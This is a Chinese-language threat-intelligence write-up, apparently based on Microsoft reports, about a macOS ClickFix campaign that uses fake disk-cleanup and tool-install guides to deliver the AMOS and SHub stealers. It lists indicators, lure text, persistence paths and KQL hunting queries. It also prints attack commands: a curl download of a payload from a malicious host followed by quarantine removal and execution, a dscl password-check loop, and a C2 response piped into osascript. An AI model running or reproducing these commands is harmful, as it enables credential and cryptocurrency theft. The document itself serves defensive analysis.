# [事件] macOS ClickFix 假磁盘清理与系统工具指南终端命令投递AMOS

* **攻击类型**：ClickFix命令诱导（macOS 假系统工具与磁盘清理排障指南终端命令投递窃密木马）
* **活跃时间与地区**：2025.05 – 2026.05 · 全球 macOS 用户（涵盖英语、日语等多语种落地页；2025 年 5 月末起以仿冒美国 Spectrum 验证页切入，2026 年 1 月–5 月扩展为跨多博客与笔记平台的系统工具/磁盘清理指南活动）
* **涉事软件与样本**：
  * **恶意家族**：`AMOS`（Atomic macOS Stealer，含 Poseidon / Odyssey 变种）、`SHub Stealer`、`Macsync`（Microsoft Defender 检出 `Trojan:MacOS/Multiverze`、`Trojan:MacOS/SuspMalScript`、`Behavior:MacOS/SuspAmosExecution`、`Behavior:MacOS/SuspOsascriptExec`、`Behavior:MacOS/SuspDownloadFileExec`、`Behavior:MacOS/SuspPassSteal`、`Trojan:MacOS/SuspDecodeExec`、`Behavior:MacOS/SuspInfoExfil`、`Trojan:MacOS/SuspMacSyncExfil`）
  * **诱饵站点与托管平台**：`cleanmymacos[.]org`、`mac-storage-guide.squarespace[.]com`、`claudecodedoc[.]squarespace[.]com`、`domenpozh[.]net`（仿冒 GitHub macOS 下载页）、`macos-disk-space[.]medium[.]com`、`macclean[.]craft[.]me`、`apple-mac-fix-hidden[.]medium[.]com`、`panel-spectrum[.]net`
  * **载荷投递与 C2 基础设施**：早期 AMOS 载荷 URL `[https://applemacios.com/getrur/update](https://applemacios.com/getrur/update)`、`applemacios[.]com/vv/install.sh`、`applemacios[.]com/vv/update`；Loader 活动 C2（`rapidfilevault4[.]sbs`、`coco-fun2[.]com`、`dialerformac[.]com`、`swift-sh[.]com` 等 60 余个域名，端点 `/api/bot/heartbeat`、`/api/debug/event`、`/gate/chunk`）；Script 活动载荷与 C2（`cauterizespray[.]icu/script[.]sh`、`enslaveculprit[.]digital/script[.]sh`、`0x666[.]info`、`honestly[.]ink`、`95.85.251[.]177`、`pla7ina[.]cfd`、`play67[.]cc`，Telegram 回退信道 `hxxps://t[.]me/ax03bot`）；Helper/AMOS 活动基础设施（`rvdownloads[.]com`、`reachnv[.]com`、`45.94.47[.]204/api/`、`138.124.93[.]32/contact`、`avipstudios[.]com/contact`、`wusetail[.]com`、`malext[.]com` 等）
  * **关联样本 SHA-256**：`9d2da07aa6e7db3fbc36b36f0cfd74f78d5815f5ba55d0f0405cdd668bd13767`、`7ca42f1f23dbdc9427c9f135815bb74708a7494ea78df1fbc0fc348ba2a161ae`、`241a50befcf5c1aa6dab79664e2ba9cb373cc351cb9de9c3699fd2ecb2afab05`、`522fdfaff44797b9180f36c654f77baf5cdeaab861bbf372ccfc1a5bd920d62e`
  * **被木马化替换的正规钱包应用**：`Ledger Wallet.app`（`app.zip`）、`Trezor Suite.app`（`apptwo.zip`）、`Exodus.app`（`appex.zip`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触与引流（SEO 假清理排障指南与仿冒验证着陆页）

* **行为序列与强迫交互**：
  1. **早期版本（2025 年 5 月–6 月）**：攻击者将目标用户重定向至仿冒美国通信服务商 Spectrum 的 ClickFix 着陆页（`panel-spectrum[.]net`），以假人机验证（CAPTCHA）阻拦访问并诱导点击 `"Alternate verification"`；有意思的是，即使访问者使用 macOS，界面仍展示 Windows 操作步骤，但后台已根据 UA 向剪贴板写入 macOS 专用命令。
  2. **演化版本（2026 年 1 月–5 月）**：攻击者放弃传统需要手动拖拽安装的 `.dmg` 磁盘映像，转向在 Medium（如 `macos-disk-space[.]medium[.]com`、`apple-mac-fix-hidden[.]medium[.]com`）、Craft 笔记（如 `macclean[.]craft[.]me`）、Squarespace（如 `mac-storage-guide.squarespace[.]com`、`claudecodedoc[.]squarespace[.]com`）及独立站点（如 `cleanmymacos[.]org`、`domenpozh[.]net`）发布多语种（含英语、日语等）macOS 磁盘空间优化、系统排障修复或 GitHub 工具安装指南，利用搜索引擎检索需求精准触达 macOS 用户。
* **真实诱骗原话 / 界面文案**：

> **【仿冒 GitHub macOS 工具下载页与早期验证按钮原话】**
> * 早期 Spectrum 仿冒页按钮：`"Alternate verification"`（备用验证）
> * 2026 年仿冒 GitHub 下载页（`domenpozh.net`）：`"Download for macOS"`（下载 macOS 版）、`"Verified Publisher"`（已验证发布者）
> * `"Terminal installation"`（终端安装）
> * `"Advanced users can perform installation with a single terminal command."`（高级用户可通过单条终端命令完成安装。）

#### 阶段 2：诱导复制终端命令并粘贴执行（绕过 Gatekeeper 校验）

* **行为序列与强迫交互**：
  1. 仿冒指南或工具下载页在显著位置提供一键 `"Copy"` 按钮与 Base64 编码的 Shell 命令框，并附上极其详尽的图文步骤，指导用户使用快捷键 `Command (⌘) + Space` 打开 Spotlight 搜索、键入 `"Terminal"` 并回车启动系统终端。
  2. 页面要求用户将复制的命令直接粘贴至 Terminal 并按 `Return` 执行。由于通过 Finder 打开的应用包（`.app` / `.dmg`）会触发 macOS Gatekeeper 的代码签名与公证（Notarization）检查，而直接经由 Terminal 调用 `curl`、`zsh` 或 `osascript` 下载并运行的脚本**完全不经 Gatekeeper 同等评估**，从而令恶意载荷以用户主动命令调用的方式绕过常规应用投递防护。
  3. 2026 年观测到的三路平行活动在此阶段呈现不同投递形式：
     * **Loader 活动**（2026.02 起）：`curl` 拉取远程 `zsh` 加载器，经 Base64 解码与 Gzip 解压后直接 `eval` 执行；
     * **Script 活动**（2026.04 起）：Base64 命令解码为单行管道指令，从网络流直接拉起远程 `script.sh`（不落盘）；
     * **Helper / Update 活动（AMOS）**（2026.01 起）：一线脚本经 Base64 解码与 Gunzip 解压后，通过 `curl -o /tmp/helper` 或 `/tmp/update`（早期亦用 `curl -o /tmp/update https://applemacios.com/getrur/update`）拉取第二阶段 Mach-O 可执行文件。
* **真实诱骗原话 / 界面文案**：

> **【`domenpozh.net` 终端打开与粘贴执行引导原话】**
> * `"How to open Terminal on Mac"`（如何在 Mac 上打开终端）
> * `"1. Press Command (⌘) + Space to open Spotlight Search."`（1. 按 Command (⌘) + Space 打开聚焦搜索。）
> * `"2. Type \"Terminal\" and press Return to launch it."`（2. 输入 "Terminal" 并按 Return 键启动。）
> * `"3. Once the Terminal window is open, you can proceed with the steps below."`（3. 终端窗口打开后，即可继续执行以下步骤。）
> * `"Installation via Terminal command"`（通过终端命令安装）
> * `"1. Copy the installation command above."`（1. 复制上方的安装命令。）
> * `"2. Open the terminal on your device and paste the command, then press the \"Return\" button."`（2. 打开设备上的终端并粘贴命令，然后按 "Return" 键。）
> * `"3. Enter your device password and confirm the installation."`（3. 输入您的设备密码并确认安装。）

![阶段 2 实景（报告原图）：仿冒 GitHub macOS 下载页 domenpozh.net 的 Terminal 安装诱导界面与 Spotlight 打开终端教程](../assets/report_screenshots/p4_cf/www-microsoft-com-4fc8e42fed_78d1923b.png)

#### 阶段 3：端内环境检测与 `dscl` 死循环弹窗套取开机密码

* **行为序列与强迫交互**：
  1. **反分析与环境门控**：
     * Loader 活动中的侦察加载器收集键盘区域（Keyboard locale）、主机名、系统版本与外网 IP，若检测到俄语/独联体（CIS）键盘布局则立即向 C2 上报 `cis_blocked` 事件并终止运行；否则上报 `loader_requested` 并在内存中通过 `osascript` 直接运行远程 AppleScript。
     * Helper（AMOS）活动的 AppleScript 暂存器调用 `system_profiler` 检查内存与硬件配置，若匹配 `QEMU`、`VMware`、`KVM`、`Chip: Unknown`、`Intel Core 2`、`Virtual Machine` 或 `VirtualMac` 等虚拟化/沙箱特征则提前退出。
  2. **高仿系统密码框死循环套取凭证**：无论早期 2025 年波次还是 2026 年 Loader 与 Helper（AMOS）活动，恶意脚本均伪装成安装 `"helper"` 组件或确认安装，持续向受害者弹出系统密码输入框（如提示 `System Password:`），并使用 macOS 原生目录服务工具 `dscl . -authonly <username>` 实时校验输入密码的真伪。若密码错误则死循环重弹，直至受害者输入正确开机密码。
  3. **校验通过与提权去隔离**：密码验证通过后，2025 年波次将密码写入 `/tmp/.pass` 并借助 `sudo -S xattr -c` 移除 `/tmp/update` 的隔离属性及 `chmod +x` 赋权运行；2026 年 Loader 活动向 C2 回传 `password_obtained` 事件；Helper（AMOS）活动则利用该密码完成提权，准备写入系统级 `LaunchDaemon` 持久化配置。
* **真实诱骗原话 / 界面文案**：

> **【伪装辅助工具安装密码弹窗原话与转述】**
> * 2025 年波次终端/弹窗密码提示：`"System Password:"`（系统密码：）
> * 2026 年下载页预先铺垫话术：`"3. Enter your device password and confirm the installation."`（3. 输入您的设备密码并确认安装。）
>
> **【原文转述话术】**
> * 微软报告指出，窃密木马在运行过程中伪装为正在安装 `"helper"` 实用工具，持续弹窗提示受害者输入其 macOS 登录密码，并调用 `dscl` 在本地核验密码正确性。

#### 阶段 4：全面窃密、钱包应用木马化替换与多路径持久化控制

* **行为序列与强迫交互**：
  1. **全量敏感资产采集与打包外传**：
     * 盗取 macOS 钥匙串数据库（Keychain）、iCloud 账户数据、Chromium 系浏览器（Chrome 等）保存的账号密码、Session Cookies、自动填充数据及完整配置文件；同时采集备忘录（Notes）、媒体文件与 Telegram 会话数据。
     * Loader 活动（自标识 `SHub Stealer`）额外通过 FileGrabber 模块遍历收集小于 2 MB 的 `txt`、`pdf`、`docx`、`wallet`、`key`、`keys`、`doc`、`jpeg`、`png`、`kdbx`、`rtf`、`jpg`、`seed` 文件至 `/tmp/shub_<random ID>/FileGrabber/`。
     * 针对加密货币资产，同时收割浏览器扩展钱包（MetaMask、Phantom）及 16 款桌面钱包数据（Electrum、Coinomi、Exodus、Atomic、Wasabi、Ledger Live、Monero、Bitcoin、Litecoin、DashCore、Electrum_LTC、Electron_Cash、Guarda、Dogecoin、Trezor_Suite、Sparrow）。
     * 所有数据压缩为 `/tmp/shub_<random ID>/tmp/out.zip`、`/tmp/<random ID>/tmp/out.zip` 或 `/tmp/out.zip`，经 `curl` HTTP POST 外传至 C2 端点（Loader 传至 `/gate/chunk`，Script 传至 `/upload.php`，Helper/AMOS 传至 `/contact`），随后清除本地暂存痕迹。
  2. **替换桌面加密货币钱包为木马版本**：Loader 与 Helper（AMOS）活动均会检查本机安装的合法桌面钱包并直接替换为攻击者控制的木马化应用压缩包：`Ledger Wallet.app` 替换为 `<C2 domain>/zxc/app.zip`、`Trezor Suite.app` 替换为 `<C2 domain>/zxc/apptwo.zip`、`Exodus.app` 替换为 `<C2 domain>/zxc/appex.zip`，使受害者在毫无察觉的后续交易中持续面临资产被盗风险。
  3. **多形态持久化驻留与远控后门**：
     * **Loader 活动**：在 `~/Library/Application Support/Google/GoogleUpdate.app/Contents/MacOS/` 植入伪装成 Google 更新组件的 `GoogleUpdate` 脚本并配置 `~/LaunchAgents/com.google.keystone.agent.plist`（`RunAtLoad`），通过硬件衍生 ID 定期向 `<C2 domain>/api/bot/heartbeat` 心跳回连，接收并解码执行 Base64 远程 Shell 指令后删痕。
     * **Script 活动**：将经字符 ID 拼接混淆的 AppleScript 编排器写入 `~/Library/LaunchAgents/com.<random value>.plist`，运行时先以 Chrome macOS UA 及 `-d "check"` 探测硬编码 C2（如 `0x666[.]info`），若全部失联则自动回退访问 Telegram 机器人页面 `hxxps://t[.]me/ax03bot`，用 `sed` 从 `<span dir="auto">` 标签提取最新动态 C2 地址，再将 POST 响应直接管道输入 `osascript` 纯内存执行。
     * **Helper（AMOS）活动**：从 `<C2 domain>/zxc/kito` 下载第二阶段 Mach-O 后门写入用户主目录隐藏文件 `~/.mainhelper`（回连 `hxxp://45.94.47[.]204/api/`），同时创建轻量监控脚本 `~/.agent` 负责在后门崩溃退出时自动拉起，并借已窃取密码提权写入 `/Library/LaunchDaemons/com.finder.helper.plist`（经 `/tmp/starter` 写入，启用 `RunAtLoad` 与 `KeepAlive`），以 root 权限调用 `/bin/bash ~/.agent` 实现开机自启与进程守护。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **三路平行变种核心技术差异**：

| 维度 | Loader 活动（2026.02 起） | Script 活动（2026.04 起） | Helper / Update 活动（AMOS，2026.01 起） |
| :--- | :--- | :--- | :--- |
| **初始落盘文件** | 无（纯内存 `zsh eval` + `osascript`） | 无（网络流直接管道执行 `script.sh`） | `/tmp/helper`、`/tmp/update`（Mach-O） |
| **退出门控条件** | 检测到俄语/CIS 键盘布局（上报 `cis_blocked`） | 所有硬编码 C2 与 Telegram 备选均不可达 | `system_profiler` 匹配虚拟化/沙箱特征 |
| **数据暂存路径** | `/tmp/shub_<random ID>/tmp/out.zip` | 无固定暂存目录（直传） | `/tmp/<random ID>/tmp/out.zip` |
| **持久化机制** | `~/LaunchAgents/com.google.keystone.agent.plist` | `~/Library/LaunchAgents/com.<random value>.plist` | `/Library/LaunchDaemons/com.finder.helper.plist` + `~/.agent` + `~/.mainhelper` |
| **C2 通信模式** | `<C2>/api/bot/heartbeat` 心跳下发 Base64 指令 | 探测硬编码域失败后抓取 `t[.]me/ax03bot` `<span dir="auto">` 并 `\| osascript` | `~/.mainhelper` 直连 `45.94.47[.]204/api/` |
| **替换钱包应用** | `Ledger Wallet.app`、`Trezor Suite.app`、`Exodus.app` | 由后续下发模块处理 | `Ledger Wallet.app`、`Trezor Suite.app` |

* **典型持久化与 C2 探活指令特征**：
  * **早期 AMOS 密码校验与去隔离指令链**：
```bash
username=$(whoami)
# 循环弹窗提示 System Password: 并经目录服务校验真伪
dscl . -authonly "$username" ...
# 写入 /tmp/.pass 后下载并剥离 Gatekeeper 隔离属性
curl -o /tmp/update https://applemacios.com/getrur/update
sudo -S xattr -c /tmp/update
chmod +x /tmp/update
/tmp/update
```
  * **Script 活动 C2 探活与 Telegram 回退内存执行指令**：
```bash
/usr/bin/curl -s -H "<User-Agent>" -d "check" --connect-timeout 5 --max-time 10 <candidate_url>
curl -s -X POST <C2_URL> -H "<User-Agent>" -d "<txid>&module" | osascript
```
* **反混淆与反沙箱特征**：
  * Helper 活动 AppleScript 采用数组减法混淆（array subtraction obfuscation）隐藏字符串与命令；Script 活动采用字符 ID 拼接（character ID concatenation）混淆 AppleScript 逻辑。
  * Helper 活动通过 `system_profiler` 检测 `QEMU`、`VMware`、`KVM`、`Chip: Unknown`、`Intel Core 2`、`Virtual Machine`、`VirtualMac` 等硬件/虚拟化标识，命中即提前中止。
* **Microsoft Defender 猎捕查询锚点（KQL 特征片段）**：
```kql
// Loader / Helper / Update 初始落地行为
DeviceNetworkEvents | where InitiatingProcessCommandLine has_any ("loader.sh?build=","payload.applescript?build=")
DeviceFileEvents | where InitiatingProcessCommandLine has_all("curl", "/tmp/helper","-o") or InitiatingProcessCommandLine has_all("curl", "/tmp/update","-o")

// 持久化与心跳外传行为
DeviceFileEvents | where InitiatingProcessCommandLine =="base64 -d" | where FolderPath endswith @"Library/Application Support/Google/GoogleUpdate.app/Contents/MacOS/GoogleUpdate"
DeviceProcessEvents | where ProcessCommandLine has_all("/api/bot/heartbeat","post","curl") or ProcessCommandLine has_all("curl","POST","txid","osascript","bmodule","max-time")
DeviceProcessEvents | where InitiatingProcessFileName =="osascript" | where ProcessCommandLine has_all ("sh","echo","-c", "cp","/tmp/starter",".plist")
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [ClickFix campaign uses fake macOS utilities lures to deliver infostealers - Microsoft (2026-05-06)](https://www.microsoft.com/en-us/security/blog/2026/05/06/clickfix-campaign-uses-fake-macos-utilities-lures-deliver-infostealers)
  * [Think before you Click(Fix): Analyzing the ClickFix social engineering technique - Microsoft](https://www.microsoft.com/en-us/security/blog/2025/08/21/think-before-you-clickfix-analyzing-the-clickfix-social-engineering-technique)
